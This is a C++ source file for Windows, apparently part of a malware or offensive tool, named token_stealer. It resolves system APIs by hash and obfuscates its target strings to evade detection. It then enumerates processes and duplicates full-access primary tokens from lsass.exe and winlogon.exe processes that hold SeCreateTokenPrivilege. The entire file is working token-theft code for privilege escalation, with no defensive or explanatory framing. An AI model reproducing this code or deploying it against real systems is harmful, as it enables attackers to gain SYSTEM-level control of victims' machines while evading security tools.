#include "pch.h"
#include "token_stealer.h"
#include <tlhelp32.h>
#include <vector>

#include "api_resolver.h"
#include "obfuscated_string.h"

namespace {

constexpr rpc::api::ObfuscatedAscii kSeCreateTokenPrivilege{
    "SeCreateTokenPrivilege"};
constexpr rpc::api::ObfuscatedAscii kLsassProcess{"lsass.exe"};
constexpr rpc::api::ObfuscatedAscii kWinlogonProcess{"winlogon.exe"};

bool HasSeCreateTokenPrivilege(HANDLE hToken) {
    const auto lookupPrivilegeValueW =
        rpc::api::Resolve<decltype(&LookupPrivilegeValueW)>(
            rpc::api::H_LookupPrivilegeValueW);
    const auto getTokenInformation =
        rpc::api::Resolve<decltype(&GetTokenInformation)>(
            rpc::api::H_GetTokenInformation);
    const auto getLastError =
        rpc::api::Resolve<decltype(&GetLastError)>(rpc::api::H_GetLastError);
    if (lookupPrivilegeValueW == nullptr ||
        getTokenInformation == nullptr ||
        getLastError == nullptr) {
        return false;
    }

    const std::wstring privilegeName =
        rpc::api::DecodeWideString(kSeCreateTokenPrivilege);
    LUID luid;
    if (!lookupPrivilegeValueW(NULL, privilegeName.c_str(), &luid)) {
        return false;
    }

    DWORD length = 0;
    getTokenInformation(hToken, TokenPrivileges, NULL, 0, &length);
    if (getLastError() != ERROR_INSUFFICIENT_BUFFER) return false;

    std::vector<BYTE> buffer(length);
    PTOKEN_PRIVILEGES pPrivs = (PTOKEN_PRIVILEGES)buffer.data();

    if (getTokenInformation(hToken, TokenPrivileges, pPrivs, length, &length)) {
        for (DWORD i = 0; i < pPrivs->PrivilegeCount; i++) {
            if (pPrivs->Privileges[i].Luid.LowPart == luid.LowPart &&
                pPrivs->Privileges[i].Luid.HighPart == luid.HighPart) {
                return true;
            }
        }
    }

    return false;
}

} // namespace

std::vector<HANDLE> ScanAndStealTokens() {
    const std::wstring lsassProcess =
        rpc::api::DecodeWideString(kLsassProcess);
    const std::wstring winlogonProcess =
        rpc::api::DecodeWideString(kWinlogonProcess);
    const auto createToolhelp32Snapshot =
        rpc::api::Resolve<decltype(&CreateToolhelp32Snapshot)>(
            rpc::api::H_CreateToolhelp32Snapshot);
    const auto process32FirstW =
        rpc::api::Resolve<decltype(&Process32FirstW)>(
            rpc::api::H_Process32FirstW);
    const auto process32NextW =
        rpc::api::Resolve<decltype(&Process32NextW)>(
            rpc::api::H_Process32NextW);
    const auto openProcess =
        rpc::api::Resolve<decltype(&OpenProcess)>(rpc::api::H_OpenProcess);
    const auto openProcessToken =
        rpc::api::Resolve<decltype(&OpenProcessToken)>(
            rpc::api::H_OpenProcessToken);
    const auto duplicateTokenEx =
        rpc::api::Resolve<decltype(&DuplicateTokenEx)>(
            rpc::api::H_DuplicateTokenEx);
    const auto closeHandle =
        rpc::api::Resolve<decltype(&CloseHandle)>(rpc::api::H_CloseHandle);
    if (createToolhelp32Snapshot == nullptr ||
        process32FirstW == nullptr ||
        process32NextW == nullptr ||
        openProcess == nullptr ||
        openProcessToken == nullptr ||
        duplicateTokenEx == nullptr ||
        closeHandle == nullptr) {
        return {};
    }

    std::vector<HANDLE> stolenTokens;
    HANDLE hSnapshot = createToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) return stolenTokens;

    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(PROCESSENTRY32W);

    if (!process32FirstW(hSnapshot, &pe)) {
        closeHandle(hSnapshot);
        return stolenTokens;
    }

    do {
        if (pe.th32ProcessID == 0 || pe.th32ProcessID == 4)
            continue;

        HANDLE hProcess = openProcess(PROCESS_QUERY_INFORMATION, FALSE, pe.th32ProcessID);
        if (!hProcess) {
            hProcess = openProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pe.th32ProcessID);
        }

        if (!hProcess) continue;

        HANDLE hToken = NULL;
        if (!openProcessToken(hProcess, TOKEN_QUERY | TOKEN_DUPLICATE, &hToken)) {
            closeHandle(hProcess);
            continue;
        }

        if (!HasSeCreateTokenPrivilege(hToken)) {
            closeHandle(hToken);
            closeHandle(hProcess);
            continue;
        }

        HANDLE hNewToken = NULL;
        if (duplicateTokenEx(
            hToken,
            TOKEN_ALL_ACCESS,
            NULL,
            SecurityImpersonation,
            TokenPrimary,
            &hNewToken)) {
            if (_wcsicmp(pe.szExeFile, lsassProcess.c_str()) != 0 &&
                _wcsicmp(pe.szExeFile, winlogonProcess.c_str()) != 0) {
                closeHandle(hNewToken);
            } else {
                stolenTokens.push_back(hNewToken);
            }
        }

        closeHandle(hToken);
        closeHandle(hProcess);

    } while (process32NextW(hSnapshot, &pe));

    closeHandle(hSnapshot);
    return stolenTokens;
}
